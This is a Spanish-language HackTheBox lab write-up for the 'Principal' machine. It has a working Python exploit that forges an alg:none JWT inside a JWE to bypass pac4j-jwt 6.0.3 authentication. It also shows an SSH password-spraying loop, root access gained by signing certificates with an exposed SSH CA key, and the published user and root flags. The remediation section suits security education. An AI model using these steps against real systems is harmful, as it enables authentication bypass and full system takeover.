# 🖥️ HTB — Principal

<div align="center">

![HTB](https://img.shields.io/badge/HackTheBox-9FEF00?style=for-the-badge&logo=hackthebox&logoColor=black)
![Linux](https://img.shields.io/badge/Linux-FCC624?style=for-the-badge&logo=linux&logoColor=black)
![Medium](https://img.shields.io/badge/Difficulty-Medium-yellow?style=for-the-badge)
![Status](https://img.shields.io/badge/Status-Pwned-9FEF00?style=for-the-badge)

</div>

---

## 📋 Información general

| Campo | Detalle |
|-------|---------|
| **Nombre** | Principal |
| **OS** | Linux (Ubuntu 24.04) |
| **Dificultad** | Medium |
| **IP** | `10.129.244.220` |
| **User flag** | `287b2e7123155fb5a81f60e58726f7a1` |
| **Root flag** | `f54cd2272dc204ff52b778a41da47b56` |

---

## 🧠 Técnicas utilizadas

| Técnica | Descripción |
|---------|-------------|
| **JavaScript source analysis** | Extracción de endpoints, lógica de auth y esquema de tokens desde el JS del frontend |
| **JWKS enumeration** | Obtención de la clave pública RSA desde `/api/auth/jwks` |
| **JWE nested token forgery** | Cifrado de un JWT malicioso con la clave pública del servidor para bypass de autenticación |
| **JWT `alg:none` attack** | Creación de tokens sin firma cuando el servidor no valida el algoritmo del inner JWT |
| **Credential exposure via API** | Contraseña en texto plano expuesta en endpoint de configuración autenticado |
| **Linux group enumeration** | Identificación de accesos privilegiados mediante membresía en grupos no estándar |
| **SSH Certificate Authority abuse** | Uso de una CA key robada para firmar certificados y autenticarse como root |

---

## 🔗 Cadena de ataque

```
[Nmap]  puerto 8080 → Jetty + pac4j-jwt/6.0.3
   │
   └─▶ [/static/js/app.js]  endpoints + estructura JWT (JWE anidado)
            │
            └─▶ [/api/auth/jwks]  RSA public key (kid: enc-key-1)
                     │
                     └─▶ [JWT Forgery]  JWE{ alg:none + ROLE_ADMIN }
                                  │
                                  └─▶ [/api/settings]  password: D3pl0y_$$H_Now42!
                                           │
                                           └─▶ [SSH]  svc-deploy → user.txt ✓
                                                    │
                                                    └─▶ [grupo: deployers]  /opt/principal/ssh/ca
                                                             │
                                                             └─▶ [SSH-CA]  cert para root → root.txt ✓
```

---

## 📡 Fase 1 — Reconocimiento

### Escaneo de puertos

```bash
nmap -sC -sV -oN scan_principal.txt 10.129.244.220
```

**Resultados:**

| Puerto | Estado | Servicio | Versión |
|--------|--------|----------|---------|
| `22/tcp` | open | SSH | OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 |
| `8080/tcp` | open | HTTP | Jetty (Java) |

> [!IMPORTANT]
> El header de respuesta HTTP incluye `X-Powered-By: pac4j-jwt/6.0.3` — revela el framework de autenticación y su versión exacta, dato clave para buscar vulnerabilidades específicas.

---

## 🌐 Fase 2 — Enumeración Web

### Análisis de `/static/js/app.js`

El HTML del login carga `/static/js/app.js`. Este archivo expone toda la arquitectura interna:

```javascript
/**
 * Token handling:
 * - Tokens son JWE cifrados con RSA-OAEP-256 + A128GCM
 * - Inner JWT firmado con RS256
 * - JWKS en /api/auth/jwks provee la public key de cifrado
 * - Claims: sub, role, iss, iat, exp
 */

const JWKS_ENDPOINT      = '/api/auth/jwks';
const AUTH_ENDPOINT      = '/api/auth/login';
const DASHBOARD_ENDPOINT = '/api/dashboard';
const USERS_ENDPOINT     = '/api/users';
const SETTINGS_ENDPOINT  = '/api/settings';

const ROLES = {
    ADMIN:   'ROLE_ADMIN',
    MANAGER: 'ROLE_MANAGER',
    USER:    'ROLE_USER'
};
```

> [!TIP]
> Los archivos JavaScript del frontend suelen exponer endpoints internos, roles del sistema y lógica de autenticación. Siempre revisar el JS antes de intentar ataques más complejos.

### Obtención de la clave pública RSA

```bash
curl http://10.129.244.220:8080/api/auth/jwks
```

```json
{
  "keys": [{
    "kty": "RSA",
    "e": "AQAB",
    "kid": "enc-key-1",
    "n": "lTh54vtBS1NAWrxAFU1NEZdrVxPeSMhHZ5NpZX..."
  }]
}
```

> [!NOTE]
> **JWKS (JSON Web Key Set):** Endpoint estándar que expone las claves públicas del servidor. En este caso es la clave de *cifrado* RSA para JWE — no la de firma. Esta distinción es crítica para entender el ataque.

---

## 💥 Fase 3 — Explotación Web

### Comprensión del token JWE anidado

El flujo de autenticación legítimo:

```
Login → Servidor genera:

  JWE (RSA-OAEP-256 + A128GCM)
   └─ cifrado con clave privada RSA del servidor
       │
       └─▶ inner JWS (RS256)
             └─ firmado con clave privada RS256
                 └─▶ claims: { sub, role, iss, iat, exp }
```

### Vulnerabilidad — JWT `alg:none` en JWE anidado

> [!WARNING]
> **pac4j-jwt 6.0.3** valida correctamente el cifrado JWE pero **no exige firma en el inner JWT**. Si el inner JWT declara `"alg": "none"`, el servidor lo acepta sin validar la firma.

**Flujo del ataque:**

```
Atacante:
  1. Obtiene RSA public key desde /api/auth/jwks  (pública, sin auth)
  2. Crea inner JWT con alg:none y role:ROLE_ADMIN (sin firma)
  3. Cifra ese JWT como JWE usando la public key del servidor

Servidor:
  1. Descifra JWE correctamente ✓
  2. Lee inner JWT con alg:none
  3. NO verifica firma  ← vulnerabilidad
  4. Acepta claims → autenticado como ROLE_ADMIN ✓
```

### Script de explotación

<details>
<summary><b>📄 forge_token.py — ver código completo</b></summary>

```python
#!/usr/bin/env python3
"""
HTB - Principal | JWT alg:none exploit
Forja un JWE con inner JWT sin firma para bypassear autenticación en pac4j-jwt 6.0.3

Uso:
    pip install jwcrypto
    python3 forge_token.py
"""

from jwcrypto import jwt as jwcrypto_jwt, jwk
import json, time, urllib.request, base64, subprocess

TARGET = "http://10.129.244.220:8080"

def b64url_encode(data):
    if isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

def forge_token(username="admin", role="ROLE_ADMIN"):
    # 1. Obtener clave pública RSA del servidor
    resp = urllib.request.urlopen(f"{TARGET}/api/auth/jwks")
    server_pub_key = jwk.JWK(**json.loads(resp.read())['keys'][0])

    # 2. Crear inner JWT sin firma (alg:none)
    now = int(time.time())
    header  = {"alg": "none"}
    payload = {
        "sub": username,
        "role": role,
        "iss": "principal-platform",
        "iat": now,
        "exp": now + 3600
    }
    inner_jwt = (
        f"{b64url_encode(json.dumps(header))}"
        f".{b64url_encode(json.dumps(payload))}."
    )

    # 3. Cifrar el inner JWT como JWE con la public key del servidor
    jwe_token = jwcrypto_jwt.JWT(
        header={"alg": "RSA-OAEP-256", "enc": "A128GCM", "kid": "enc-key-1"},
        claims=inner_jwt
    )
    jwe_token.make_encrypted_token(server_pub_key)
    return jwe_token.serialize()

if __name__ == "__main__":
    token = forge_token()
    print(f"[+] Token forjado:\n{token}\n")

    for endpoint in ["/api/dashboard", "/api/users", "/api/settings"]:
        r = subprocess.run(
            ["curl", "-s", "-H", f"Authorization: Bearer {token}",
             f"{TARGET}{endpoint}"],
            capture_output=True, text=True
        )
        print(f"[*] {endpoint}:")
        try:
            print(json.dumps(json.loads(r.stdout), indent=2)[:600])
        except:
            print(r.stdout[:600])
        print()
```

</details>

### Acceso a endpoints protegidos

```bash
TOKEN=$(python3 exploits/forge_token.py | head -2 | tail -1)

curl -s -H "Authorization: Bearer $TOKEN" \
  http://10.129.244.220:8080/api/users | python3 -m json.tool

curl -s -H "Authorization: Bearer $TOKEN" \
  http://10.129.244.220:8080/api/settings | python3 -m json.tool
```

### Datos extraídos

**`/api/users` — Lista de usuarios del sistema:**

| Username | Rol | Info |
|----------|-----|------|
| `admin` | ROLE_ADMIN | Sarah Chen — IT Security |
| **`svc-deploy`** | **deployer** | **Service account — SSH certificate auth** |
| `jthompson` | ROLE_USER | Backend team lead |
| `amorales` | ROLE_USER | Frontend developer |
| `bwright` | ROLE_MANAGER | Operations manager |
| `kkumar` | ROLE_ADMIN | Security analyst (inactive) |
| `mwilson` | ROLE_USER | QA engineer |
| `lzhang` | ROLE_MANAGER | Engineering director |

**`/api/settings` — Credencial en texto plano:**

```json
{
  "security": {
    "encryptionKey": "D3pl0y_$$H_Now42!"
  },
  "infrastructure": {
    "sshCertAuth": "enabled",
    "sshCaPath": "/opt/principal/ssh/"
  }
}
```

> [!CAUTION]
> Credencial hardcodeada en un endpoint de configuración. Aunque el endpoint requiere autenticación, una vez bypasseada queda totalmente expuesta.

---

## 🚪 Fase 4 — Acceso Inicial (Foothold)

### Validación de credenciales vía SSH

Con la contraseña `D3pl0y_$$H_Now42!` probamos todos los usuarios conocidos:

```bash
cat > /tmp/askpass.sh << 'EOF'
#!/bin/bash
echo 'D3pl0y_$$H_Now42!'
EOF
chmod +x /tmp/askpass.sh

for user in admin svc-deploy jthompson amorales bwright kkumar mwilson lzhang; do
  result=$(SSH_ASKPASS=/tmp/askpass.sh DISPLAY=:0 setsid ssh \
    -o StrictHostKeyChecking=no \
    -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no \
    $user@10.129.244.220 'whoami' 2>&1)
  echo "$user → $result"
done
```

**Resultado:** Solo `svc-deploy` autentica correctamente.

```bash
ssh svc-deploy@10.129.244.220
# Password: D3pl0y_$$H_Now42!
```

### 🚩 User Flag

```
287b2e7123155fb5a81f60e58726f7a1
```

---

## 🔍 Fase 5 — Enumeración Post-Explotación

### Contexto del usuario

```bash
id
# uid=1001(svc-deploy) gid=1002(svc-deploy) groups=1002(svc-deploy),1001(deployers)
```

> [!TIP]
> Siempre investigar grupos no estándar. El grupo `deployers` no es nativo del sistema — suele otorgar acceso a recursos sensibles relacionados con despliegues y automatización.

### Recursos accesibles por el grupo `deployers`

```bash
find / -group deployers -readable 2>/dev/null
```

```
/etc/ssh/sshd_config.d/60-principal.conf
/opt/principal/ssh/
/opt/principal/ssh/README.txt
/opt/principal/ssh/ca            ← clave PRIVADA del SSH CA
```

### Configuración SSH personalizada

```bash
cat /etc/ssh/sshd_config.d/60-principal.conf
```

```
PubkeyAuthentication yes
PasswordAuthentication yes
PermitRootLogin prohibit-password
TrustedUserCAKeys /opt/principal/ssh/ca.pub
```

> [!NOTE]
> **`TrustedUserCAKeys`:** Indica a sshd que confíe en cualquier certificado SSH firmado por este CA. Quien controle la **clave privada** del CA puede emitir certificados válidos para cualquier usuario del sistema, incluido `root`.

### Clave privada del CA expuesta

```bash
cat /opt/principal/ssh/ca
# -----BEGIN OPENSSH PRIVATE KEY-----
# b3BlbnNzaC1rZXktdjEAAAAEbm9uZQAAAAAAAAABAAA...
# -----END OPENSSH PRIVATE KEY-----
```

> [!CAUTION]
> La clave privada del SSH CA es legible por cualquier miembro del grupo `deployers`. Esto permite firmar certificados SSH para cualquier usuario del sistema.

---

## ⬆️ Fase 6 — Escalada de Privilegios

### Concepto — SSH Certificate Authority

> Un SSH CA es un par de claves usado para *firmar* claves públicas de usuarios. El sshd configurado con `TrustedUserCAKeys` autenticará a cualquier usuario cuya clave esté firmada por ese CA, sin necesidad de `authorized_keys`. Con la clave privada del CA podemos emitir certificados para **cualquier usuario**, incluyendo `root`.

### Explotación

```bash
# 1. Guardar la clave privada del CA (exfiltrada de /opt/principal/ssh/ca)
cat > /tmp/ca_key << 'EOF'
-----BEGIN OPENSSH PRIVATE KEY-----
<contenido de /opt/principal/ssh/ca>
-----END OPENSSH PRIVATE KEY-----
EOF
chmod 600 /tmp/ca_key

# 2. Generar keypair temporal
ssh-keygen -t rsa -b 2048 -f /tmp/root_key -N "" -q

# 3. Firmar nuestra public key con el CA para el principal "root"
#    -s  clave privada del CA
#    -I  identidad/label del certificado
#    -n  principals autorizados (usuarios del sistema)
#    -V  validez del certificado
ssh-keygen -s /tmp/ca_key \
           -I "root_cert" \
           -n root \
           -V +1h \
           /tmp/root_key.pub

# 4. Autenticar como root con el certificado firmado
ssh -o StrictHostKeyChecking=no \
    -i /tmp/root_key \
    -i /tmp/root_key-cert.pub \
    root@10.129.244.220
```

### 🚩 Root Flag

```
f54cd2272dc204ff52b778a41da47b56
```

---

## 🛡️ Vulnerabilidades identificadas

| # | Vulnerabilidad | CWE | Impacto |
|---|---------------|-----|---------|
| 1 | JWT `alg:none` aceptado en inner JWT de JWE | CWE-347 | Bypass de autenticación completo |
| 2 | Contraseña en texto plano en endpoint API | CWE-312 | Exposición de credenciales |
| 3 | Clave privada SSH CA con permisos de grupo | CWE-732 | Escalada de privilegios a root |
| 4 | `PermitRootLogin prohibit-password` no protege contra cert auth | CWE-285 | Acceso root sin contraseña |

---

## 🔧 Remediación

<details>
<summary><b>1. JWT alg:none bypass</b></summary>

Configurar lista blanca de algoritmos en pac4j:

```java
JwtAuthenticator authenticator = new JwtAuthenticator();
// Solo permitir RS256 — nunca aceptar alg:none
authenticator.addSignatureConfiguration(
    new RSASignatureConfiguration(rsaKeyPair)
);
```

</details>

<details>
<summary><b>2. Credenciales en API</b></summary>

- Nunca retornar secrets en respuestas de API.
- Usar variables de entorno o un gestor de secretos (Vault, AWS Secrets Manager).
- Auditar todos los endpoints autenticados para detectar información sensible en respuestas.

</details>

<details>
<summary><b>3. Permisos del SSH CA</b></summary>

```bash
chown root:root /opt/principal/ssh/ca
chmod 600 /opt/principal/ssh/ca
```

</details>

<details>
<summary><b>4. Restricción de principals SSH</b></summary>

```
# /etc/ssh/sshd_config
AuthorizedPrincipalsFile /etc/ssh/auth_principals/%u
```

Solo incluir principals explícitamente autorizados por cuenta. No crear el archivo para `root` si no debe tener acceso por certificado.

</details>

---

<div align="center">

*Write-up realizado en entorno controlado de HackTheBox — uso educativo*

</div>
